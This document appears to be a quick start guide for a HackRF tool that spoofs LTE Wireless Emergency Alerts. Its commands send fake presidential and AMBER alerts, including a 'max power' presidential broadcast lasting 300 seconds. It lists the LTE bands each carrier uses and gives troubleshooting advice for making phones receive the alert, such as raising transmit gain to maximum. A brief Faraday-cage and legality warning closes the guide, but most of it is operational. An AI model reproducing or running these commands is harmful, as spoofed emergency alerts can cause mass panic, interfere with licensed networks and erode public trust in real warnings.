# CMAS-HackRF Quick Start Guide

## Installation (5 minutes)

```bash
cd cmas-hackrf
chmod +x install.sh
./install.sh
```

## Basic Usage

### 1. Interactive Mode (Easiest)
```bash
sudo python3 cmas_hackrf.py -i
```
Follow the prompts to select alert type, message, and band.

### 2. Quick Presidential Alert
```bash
sudo python3 cmas_hackrf.py -t presidential -m "PRESIDENTIAL ALERT: Test."
```

### 3. AMBER Alert on Band 4
```bash
sudo python3 cmas_hackrf.py -t amber -b 4 -e 1950 -m "AMBER ALERT: Missing child."
```

### 4. Generate Signal Without Transmitting
```bash
python3 cmas_hackrf.py --dry-run -o alert.iq -d 10
```

Then transmit with hackrf_transfer:
```bash
hackrf_transfer -t alert.iq -f 729000000 -s 7680000 -a 1 -x 47
```

## Alert Types

| Type | Flag | Description |
|------|------|-------------|
| Presidential | `-t presidential` | Cannot be disabled on phones |
| Extreme Threat | `-t extreme` | Extreme threat to life |
| Severe Threat | `-t severe` | Severe threat to life |
| AMBER | `-t amber` | Child abduction alert |
| Test | `-t test` | Required monthly test |
| Exercise | `-t exercise` | State/local exercise |

## Common Bands

| Band | EARFCN | Frequency | Carrier |
|------|--------|-----------|---------|
| 2 | 600-1199 | 1930-1990 MHz | AT&T/Verizon |
| 4 | 1950-2399 | 2110-2155 MHz | T-Mobile |
| 12 | 5010-5179 | 729-746 MHz | Extended range |

## Example: Max Power Broadcast
```bash
sudo python3 cmas_hackrf.py \
    -t presidential \
    -m "EMERGENCY ALERT" \
    --pci 1 \
    --gain 47 \
    --band 12 \
    -d 300
```

## Troubleshooting

**"Could not open HackRF"**
- Try `sudo hackrf_info` to verify device is detected
- Check udev rules: `ls -la /etc/udev/rules.d/53-hackrf.rules`

**"Module not found"**
- Install dependencies: `pip3 install -r requirements.txt`

**Phone doesn't receive alert**
- Ensure phone has LTE enabled (not 5G only)
- Try toggling airplane mode
- Check frequency matches phone's band support
- Increase TX gain to maximum (47 dB)

## Safety

⚠️ **ONLY OPERATE IN A FARADAY CAGE**

- This tool broadcasts real cellular signals
- Illegal to operate without proper authorization
- FCC violations are federal crimes

## Files

- `cmas_hackrf.py` - Main tool
- `sib12_encoder.py` - CMAS message encoding
- `lte_generator.py` - LTE signal generation
- `hackrf_tx.py` - HackRF interface
- `install.sh` - Installation script
